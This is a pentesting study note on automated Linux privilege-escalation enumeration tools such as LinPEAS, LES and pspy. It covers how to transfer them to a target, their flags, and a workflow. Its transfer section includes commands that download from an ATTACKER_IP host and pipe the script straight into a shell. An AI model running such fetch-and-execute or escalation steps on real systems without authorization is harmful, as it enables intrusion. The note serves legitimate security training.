---
title: "Automated Enumeration Tools"
created: 2026-11-16
updated: 2026-12-25
type: tool
tags: [enumeration, linux, privesc, tool]
---

Enumeration scripts run hundreds of checks in minutes and list possible privilege escalation vectors. They can't assess context: a highlighted finding may be harmless on a given host, and a vulnerable custom script may not be reported at all. Treat the output as a list of leads to verify, and combine tools that use different methods.

---

## Tool Comparison

| Tool | Language | What It Does | Best For |
|------|----------|-------------|----------|
| **LinPEAS** | POSIX `sh` | Misconfigurations, weak permissions, credentials, and known CVEs, color-coded by severity | First tool to run; broadest coverage |
| **Linux Smart Enumeration** | Mostly POSIX `sh` | Prints only the important findings at level 0 and more at levels 1 and 2 | Quick triage at level 0 |
| **LinEnum** | Bash | Plain report of system, users, cron jobs, and SUID files, without a rating | When LinPEAS is too noisy |
| **pspy** | Go (binary) | Shows processes as they start, without root | Scheduled root jobs you can't read the configuration of, see [[Process Snooping]] |
| **LES** (Linux Exploit Suggester) | Bash | Compares kernel and package versions with a list of public exploits | Unpatched systems |
| **Linux Priv Checker** | Python | System information with common escalation vectors flagged | Hosts that have Python |

---

## Getting Tools on Target

Download releases only from the project's own page, and read what you run. The choice depends on the interpreters on the target (`command -v bash python3`) and on the available transfer methods (`command -v wget curl base64`). LinPEAS needs only a POSIX shell, and pspy is a static binary without dependencies. [[File Transfers]] lists more methods.

**HTTP server method (most common):**

```bash
# Attacker: serve the tool
python3 -m http.server 8000

# Target: download
wget http://ATTACKER_IP:8000/linpeas.sh
chmod +x linpeas.sh

# Or run it from memory, without writing a file
curl http://ATTACKER_IP:8000/linpeas.sh | sh
```

**SCP (if you have SSH creds):**

```bash
scp linpeas.sh user@TARGET:/tmp/
```

**Base64 (when no transfer tools available):**

```bash
# Attacker: encode
base64 -w0 linpeas.sh > linpeas.b64

# Target: paste and decode
cat << 'EOF' | base64 -d > linpeas.sh
<base64_content>
EOF
```

This suits small scripts. LinPEAS is large, so compress it first (`gzip -c linpeas.sh | base64 -w0`, then `base64 -d | gunzip` on the target). Compare `sha256sum` on both sides afterwards.

---

## LinPEAS

The most comprehensive tool. Color codes findings by severity:

| Color | Meaning |
|-------|---------|
| **Red on yellow** | Configuration that leads to privilege escalation (the project calls it 99% sure) |
| **Red** | Suspicious configuration that could lead to it. Verify by hand |
| **Green** | Known good, judged by name and not by content |
| **Blue** | Users without a shell, mounted devices |
| **Light cyan** | Users with a shell |
| **Light magenta** | Your current user name |

```bash
./linpeas.sh | tee /tmp/linpeas_output.txt
less -R /tmp/linpeas_output.txt          # -R keeps the colors
```

| Flag | Effect |
|------|--------|
| `-s` | Fast and stealthy: skips slow checks and writes nothing to disk |
| `-a` | All checks, including a one-minute process watch and `su` password guessing. Very noisy, don't use it on a client system without agreement |
| `-r` | Regex search for API keys. Can take hours |
| `-o` | Only the check categories you name |

The output is long, so save it with `tee` and review it section by section. Besides misconfigurations, LinPEAS lists CVEs that may apply to the kernel and installed software.

---

## Linux Exploit Suggester (LES)

LES checks for known software vulnerabilities by version. It doesn't look for misconfigurations:

```bash
./linux-exploit-suggester.sh
./linux-exploit-suggester.sh --checksec     # kernel hardening settings
```

The main fields of each result:

| Field | Meaning |
|-------|---------|
| **Exposure** | How well the exploit matches this host: `highly probable`, `probable`, or `less probable` |
| **Tags** | Distributions and kernel versions on which the exploit was tested. Prefer exploits with a tag that matches the target |
| **Download URL** | Address of the exploit source code |

**Its list isn't complete.** The project's own backlog showed Copy Fail and Dirty Frag as not yet added when checked in late 2026. A clean result doesn't cover recent kernel bugs, so check those by hand, see [[Page Cache]].

Read the exploit source before running it, and check:

- requirements, such as a compiler or a kernel option
- hard-coded offsets and the versions they apply to
- changes it makes to the system, and the risk of a crash

---

## Workflow

1. Start **pspy** in one shell and leave it running in the background.
2. Run **LinPEAS** in another shell and review the red-on-yellow findings first.
3. Verify each finding manually: who owns the file, which account runs it, and whether you can write to it.
4. Run **LES** last. Exploiting a misconfiguration carries less risk of a crash than a kernel exploit.

| Tool | Blind spot |
|------|----------------|
| LinPEAS | Flaws in the logic of custom scripts and wrappers |
| LES | All misconfigurations, and CVEs newer than its list |
| pspy | Processes that don't run during the observation period |

---

## Related Notes

- [[Basic Enumeration]] — manual enumeration commands
- [[Process Snooping]] — pspy and process monitoring in depth
- [[Methodology]] — where automated tools fit in the privesc workflow

## References

- [LinPEAS README](https://raw.githubusercontent.com/peass-ng/PEASS-ng/master/linPEAS/README.md)
- [Linux Exploit Suggester](https://github.com/The-Z-Labs/linux-exploit-suggester)
- [Linux Smart Enumeration](https://github.com/diego-treitos/linux-smart-enumeration)
- Based on: TryHackMe, [*Linux Privilege Escalation*](https://tryhackme.com/room/linprivesc)
